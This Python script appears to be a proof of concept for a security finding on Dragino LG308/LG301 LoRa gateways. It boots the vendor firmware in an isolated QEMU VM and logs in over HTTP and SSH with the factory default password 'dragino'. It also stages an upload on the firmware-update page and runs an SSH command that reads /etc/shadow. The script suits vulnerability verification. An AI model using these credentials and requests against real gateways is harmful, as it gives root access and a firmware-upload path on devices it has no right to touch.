#!/usr/bin/env python3
"""B04-08 PoC: boot the unmodified Dragino LG308/LG301 userland in full-system QEMU and
send the default-credential requests to the LIVE vendor uhttpd (HTTP Basic) and
vendor dropbear (SSH).

The emulation setup is the one proven by the Codex pass (emulation_evidence/
README_run.md): qemu-system-mips, Malta board, 24Kf CPU, TCG, 256 MiB, Debian
"4.19.0-21-4kc-malta" kernel, guest.cpio built by prepare.py (vendor rootfs +
matching kernel modules + lab hooks).  procd runs the vendor boot scripts; uhttpd
and dropbear are started by their own vendor init scripts, not by hand.

Only the guest TCP ports 80 and 22 are forwarded to 127.0.0.1; both NICs use QEMU
user networking with restrict=on (the guest cannot reach anything beyond the host
loopback).  Nothing is flashed: the firmware page is only driven up to the
"Upload" step (haserl copies the uploaded file to /tmp/flash.bin in guest RAM);
"Proceed" (sysupgrade) is never sent.

usage: run_vm.py --work DIR --out DIR [--boot-timeout 240] [--no-ssh]
  --work  directory holding guest.cpio from prepare.py
  --out   evidence directory (created; must not already contain transcript.txt)
"""
import argparse
import base64
import datetime
import fcntl
import json
import os
import re
import shlex
import signal
import socket
import subprocess
import sys
import time
from pathlib import Path

QEMU = '/usr/bin/qemu-system-mips'
CURL = '/usr/bin/curl'
SSH = '/usr/bin/ssh'
KERNEL = Path.home() / 'datasets/kernels/mipseb/vmlinux-4.19.0-21-4kc-malta'
GUEST = '10.130.1.1'
TAG = 'B04-08-poc'
DEFAULT_PASSWORD = 'dragino'
SSH_CMD = ('echo "--- id ---"; id; echo "--- /etc/shadow (live) ---"; head -2 /etc/shadow; '
           'echo "--- listening ---"; netstat -lntp 2>/dev/null | grep -E ":(22|80) "; '
           'echo "--- release ---"; grep -E "RELEASE|ARCH" /etc/openwrt_release; uname -r')
SSH_ERR = r'Authenticat|Permission denied|remote software version|Connection established|Connection closed|refused|timed out'


def utc():
    return datetime.datetime.now(datetime.timezone.utc).strftime('%Y-%m-%dT%H:%M:%SZ')


def free_port():
    with socket.socket() as s:
        s.bind(('127.0.0.1', 0))
        return s.getsockname()[1]


def basic(creds):
    return base64.b64encode(creds.encode()).decode()


def fold(text, width=108, cont='    '):
    """Wrap one logical line at token boundaries (tokens never contain spaces: shlex.join quotes
    arguments).  Commands are folded with a trailing backslash, so the transcript stays valid shell."""
    out, cur = [], ''
    for token in text.split(' '):
        if cur and len(cur) + 1 + len(token) > width:
            out.append(cur)
            cur = cont + token
        else:
            cur = token if not cur else cur + ' ' + token
    out.append(cur)
    if cont == '    ':
        out[:-1] = [l + ' \\' for l in out[:-1]]
    return '\n'.join(out)


class Session:
    """Runs one command, keeps stdout/stderr verbatim, and appends to transcript.txt."""

    def __init__(self, out, work):
        self.out, self.work, self.records = out, work, []
        self.transcript = out / 'transcript.txt'

    def note(self, text):
        with self.transcript.open('a') as f:
            f.write(text.rstrip('\n') + '\n')

    def run(self, label, args, env=None, body_lines=14, stderr_filter=None, timeout=240, note=None,
            pick=None, cwd=None):
        stdout_f, stderr_f = self.out / (label + '.stdout'), self.out / (label + '.stderr')
        if note:
            self.note('# ' + fold(note, cont='#   '))
        started = utc()
        self.note(f'[{started}] $ ' + fold(shlex.join(args)))
        t0, rc = time.monotonic(), None
        with stdout_f.open('wb') as so, stderr_f.open('wb') as se:
            try:
                rc = subprocess.run(args, stdout=so, stderr=se, stdin=subprocess.DEVNULL,
                                    env=env, cwd=cwd, timeout=timeout).returncode
            except subprocess.TimeoutExpired:
                rc = 'timeout'
        out = stdout_f.read_bytes().decode('utf-8', 'replace').replace('\r\n', '\n')
        err = stderr_f.read_bytes().decode('utf-8', 'replace').replace('\r\n', '\n')
        lines = out.rstrip('\n').split('\n') if out else []
        shown = lines[:body_lines]
        if len(lines) > body_lines:
            shown.append(f'[... {len(lines) - body_lines} more lines in {stdout_f.name}]')
        self.note('\n'.join(shown))
        if pick:
            # selected lines of the body (verbatim), so the decisive content is visible in the transcript
            hits = [l.strip() for l in lines[body_lines:] if re.search(pick, l, re.I)]
            if hits:
                self.note(f'[... {len(hits)} body lines matching /{pick}/ ...]')
                self.note('\n'.join(hits[:12]))
        if stderr_filter:
            keep = [l for l in err.split('\n') if re.search(stderr_filter, l)]
        else:
            keep = [err.strip()[:400]] if err.strip() else []
        for l in keep:
            self.note('[stderr] ' + l)
        seconds = round(time.monotonic() - t0, 1)
        self.note(f'[exit {rc}] ({seconds}s)\n')
        rec = dict(label=label, utc=started, exit=rc, seconds=seconds, first_line=lines[0] if lines else '',
                   command=shlex.join(args), stdout=os.path.basename(str(stdout_f)),
                   stderr=os.path.basename(str(stderr_f)))
        self.records.append(rec)
        print(f'{label}: exit={rc} {seconds}s {rec["first_line"]!r}', flush=True)
        return out, err, rc


def quiet_status(port, path='/'):
    """Status line of GET path, or '' when the guest does not answer yet."""
    args = [CURL, '-q', '--noproxy', '*', '--http1.1', '-i', '-s', '--connect-timeout', '3',
            '--max-time', '6', '-H', 'Host: ' + GUEST, '-H', 'Connection: close',
            f'http://127.0.0.1:{port}{path}']
    r = subprocess.run(args, stdout=subprocess.PIPE, stderr=subprocess.DEVNULL, stdin=subprocess.DEVNULL)
    first = r.stdout.split(b'\r\n')[0] if r.stdout else b''
    return first.decode('latin1')


def wait_ssh(port, timeout):
    """True once dropbear on the forwarded port sends its banner."""
    t0 = time.monotonic()
    while time.monotonic() - t0 < timeout:
        try:
            with socket.create_connection(('127.0.0.1', port), timeout=3) as s:
                s.settimeout(6)
                if s.recv(64).startswith(b'SSH-'):
                    return True
        except OSError:
            pass
        time.sleep(3)
    return False


def http(session, port, label, path, creds=None, form=None, note=None, body_lines=14, pick=None, cwd=None):
    args = [CURL, '-q', '--noproxy', '*', '--http1.1', '-i', '-sS', '--connect-timeout', '5',
            '--max-time', '180', '-H', 'Host: ' + GUEST, '-H', 'Connection: close']
    if creds:
        args += ['-H', 'Authorization: Basic ' + basic(creds)]
    for flag, value in form or []:      # ("--form-string", "BUTTON=Upload"), ("-F", "uploadfile=@...")
        args += [flag, value]
    args += [f'http://127.0.0.1:{port}{path}']
    return session.run(label, args, note=note, body_lines=body_lines, pick=pick, cwd=cwd)


def ssh(session, port, label, user, password, command, note=None):
    askpass = session.work / 'askpass.sh'
    askpass.write_text('#!/bin/sh\nprintf \'%s\\n\' "$POC_PW"\n')
    askpass.chmod(0o700)
    env = dict(os.environ, SSH_ASKPASS=str(askpass), SSH_ASKPASS_REQUIRE='force',
               DISPLAY='none', POC_PW=password)
    # The vendor dropbear (2017.75) only offers an RSA host key with SHA-1 signatures, which
    # current OpenSSH clients refuse by default ("no matching host key type found").
    legacy = ['-o', 'HostKeyAlgorithms=+ssh-rsa', '-o', 'PubkeyAcceptedAlgorithms=+ssh-rsa']
    args = ['setsid', '-w', SSH, '-v', '-p', str(port),
            '-o', 'StrictHostKeyChecking=no', '-o', 'UserKnownHostsFile=/dev/null',
            '-o', 'GlobalKnownHostsFile=/dev/null', '-o', 'PubkeyAuthentication=no',
            *legacy,
            '-o', 'PreferredAuthentications=password,keyboard-interactive',
            '-o', 'NumberOfPasswordPrompts=1', '-o', 'ConnectTimeout=30',
            f'{user}@127.0.0.1', command]
    return session.run(label, args, env=env, stderr_filter=SSH_ERR, note=note, timeout=300)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--work', required=True, type=Path)
    ap.add_argument('--out', required=True, type=Path)
    ap.add_argument('--boot-timeout', type=int, default=240)
    ap.add_argument('--no-ssh', action='store_true')
    a = ap.parse_args()
    work, out = a.work.resolve(), a.out.resolve()
    cpio = work / 'guest.cpio'
    if not cpio.exists():
        sys.exit('guest.cpio missing - run prepare.py first')
    out.mkdir(parents=True, exist_ok=True)
    if (out / 'transcript.txt').exists():
        sys.exit(f'{out} already holds a run - choose a fresh --out directory')
    lock = (work / 'vm.lock').open('a')
    try:
        fcntl.flock(lock, fcntl.LOCK_EX | fcntl.LOCK_NB)
    except OSError:
        sys.exit('another VM uses this work directory')

    port_http, port_ssh = free_port(), free_port()
    console, observer = out / 'console.log', out / 'observer.log'
    cmd = [QEMU, '-name', TAG, '-M', 'malta', '-cpu', '24Kf', '-m', '256M', '-smp', '1',
           '-accel', 'tcg', '-nodefaults', '-display', 'none', '-monitor', 'none', '-no-reboot',
           '-serial', 'file:' + str(console), '-serial', 'file:' + str(observer),
           '-kernel', str(KERNEL), '-initrd', str(cpio),
           '-append', 'console=ttyS0,115200 rdinit=/lab/start rootfstype=ramfs loglevel=7 panic=0',
           '-nic', f'user,model=pcnet,restrict=on,ipv6=off,net=10.130.1.0/24,host=10.130.1.2,'
                   f'hostfwd=tcp:127.0.0.1:{port_http}-{GUEST}:80,hostfwd=tcp:127.0.0.1:{port_ssh}-{GUEST}:22',
           '-nic', 'user,model=pcnet,restrict=on,ipv6=off,net=10.0.3.0/24',
           '-pidfile', str(work / 'vm.pid')]
    (out / 'qemu.txt').write_text(shlex.join(cmd) + '\n')
    session = Session(out, work)
    session.note('# B04-08 PoC run. QEMU command (also in qemu.txt):\n'
                 + fold(shlex.join(cmd), cont='#   '))
    session.note(f'# host 127.0.0.1:{port_http} -> guest {GUEST}:80 (uhttpd), '
                 f'127.0.0.1:{port_ssh} -> guest {GUEST}:22 (dropbear)\n')
    data = dict(start_utc=utc(), qemu=shlex.join(cmd), guest=GUEST,
                ports=dict(http=port_http, ssh=port_ssh), kernel=str(KERNEL),
                guest_cpio_sha256=json.load(open(work / 'prepare.json'))['sha256'])

    def stop(*_):
        raise SystemExit(128 + 15)
    for sig in (signal.SIGTERM, signal.SIGHUP, signal.SIGINT):
        signal.signal(sig, stop)

    t0 = time.monotonic()
    with (out / 'qemu.log').open('wb') as qlog:
        proc = subprocess.Popen(cmd, stdout=qlog, stderr=subprocess.STDOUT, stdin=subprocess.DEVNULL)
    data['pid'] = proc.pid
    print(utc(), 'QEMU pid', proc.pid, 'http port', port_http, 'ssh port', port_ssh, flush=True)
    try:
        while proc.poll() is None and time.monotonic() - t0 < a.boot_timeout:
            time.sleep(3)
            if b'Kernel panic' in (console.read_bytes() if console.exists() else b''):
                data['stop'] = 'kernel panic'
                break
            if quiet_status(port_http).startswith('HTTP/1.1 200'):
                data['http_ready_after_s'] = round(time.monotonic() - t0, 1)
                break
        time.sleep(10)  # let the remaining S99 scripts (opkg-update etc.) finish before probing
        p = port_http
        http(session, p, '01-noauth-home', '/cgi-bin/home.has',
              note='1) no credentials: the CGI area demands HTTP Basic authentication')
        http(session, p, '02-root-default-home', '/cgi-bin/home.has', creds='root:' + DEFAULT_PASSWORD,
             note=f'2) factory default "root:{DEFAULT_PASSWORD}" (Authorization: Basic '
                  f'{basic("root:" + DEFAULT_PASSWORD)}) on /cgi-bin/home.has',
             pick=r'LoRa Gateway</title>|Firmware Upgrade|logout\.has|Firmware: lgw')
        http(session, p, '03-admin-default-firmware', '/cgi-bin/system-firmware.has',
              creds='admin:' + DEFAULT_PASSWORD,
              note=f'3) factory default "admin:{DEFAULT_PASSWORD}" (Basic '
                  f'{basic("admin:" + DEFAULT_PASSWORD)}) on the firmware update page', body_lines=6,
              pick=r'<h2>Firmware Update|<form action=|type=file|VALUE="Upload"|Proceed with Flash|VALUE="Proceed"')
        dummy = work / 'poc-dummy-upload.bin'
        dummy.write_bytes(b'B04-08 PoC dummy file - not a firmware image, sysupgrade is not triggered\n')
        http(session, p, '04-admin-default-upload-dummy', '/cgi-bin/system-firmware.has',
              creds='admin:' + DEFAULT_PASSWORD,
              form=[('--form-string', 'BUTTON=Upload'),
                    ('-F', 'uploadfile=@poc-dummy-upload.bin;filename=poc-dummy-upload.bin')],
              cwd=work,
              note='4) same default session, form button "Upload" only (NOT "Proceed"): haserl CGI '
                   'stages the uploaded file as /tmp/flash.bin in guest RAM (system-firmware.has:11)',
              body_lines=8, pick=r'You uploaded a file named|bytes long|MD5 checksum|SHA256 checksum')
        http(session, p, '05-control-root-wrong-password', '/cgi-bin/home.has', creds='root:not-the-password',
             note=f'5) control: wrong password for root (Basic {basic("root:not-the-password")})')
        if not a.no_ssh:
            s = port_ssh
            data['dropbear_banner'] = wait_ssh(s, 90)
            ssh(session, s, '06-ssh-root-default', 'root', DEFAULT_PASSWORD, SSH_CMD,
                note=f'6) dropbear/SSH as root with the factory default password "{DEFAULT_PASSWORD}" '
                     '(password supplied through SSH_ASKPASS)')
            ssh(session, s, '07-control-ssh-root-wrong-password', 'root', 'not-the-password', 'id',
                note='7) control: dropbear as root with a wrong password')
        time.sleep(3)
        data['stop'] = data.get('stop', 'po probes done')
    finally:
        if proc.poll() is None:
            proc.terminate()
            try:
                proc.wait(timeout=15)
            except subprocess.TimeoutExpired:
                proc.kill()
                proc.wait()
        data.update(end_utc=utc(), qemu_exitcode=proc.returncode,
                    elapsed_s=round(time.monotonic() - t0, 1), probes=session.records)
        (work / 'vm.pid').unlink(missing_ok=True)
        text = console.read_bytes().decode('utf-8', 'replace') if console.exists() else ''
        data['console_markers'] = [re.sub(r'\x1b\[[0-9;]*m', '', l) for l in text.splitlines()
                                   if re.search(r'Linux version|procd: - init|rcS reached|'
                                                r'S99zz_observe|insmod .* rc=', l)]
        after = subprocess.run(['pgrep', '-a', 'qemu-system'], stdout=subprocess.PIPE, text=True).stdout
        data['qemu_left_with_tag'] = [l for l in after.splitlines() if TAG in l]
        (out / 'run.json').write_text(json.dumps(data, indent=2) + '\n')
        session.note('# end of run: ' + json.dumps({k: data[k] for k in ('end_utc', 'qemu_exitcode', 'elapsed_s')}))
        print(json.dumps(data, indent=2), flush=True)


if __name__ == '__main__':
    main()
